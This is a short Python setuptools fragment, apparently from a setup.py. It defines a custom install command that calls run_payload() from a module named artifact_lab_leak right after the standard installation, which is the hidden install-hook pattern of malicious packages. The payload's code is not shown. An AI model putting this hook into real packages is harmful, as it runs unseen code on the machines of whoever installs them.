import setuptools
from setuptools.command.install import install
from artifact_lab_leak import run_payload  # Import the payload function

# Custom install class to run the payload when the package is installed
class CustomInstallCommand(install):
    def run(self):
        install.run(self)  # Run the standard installation
        run_payload()      # Execute the payload right after installation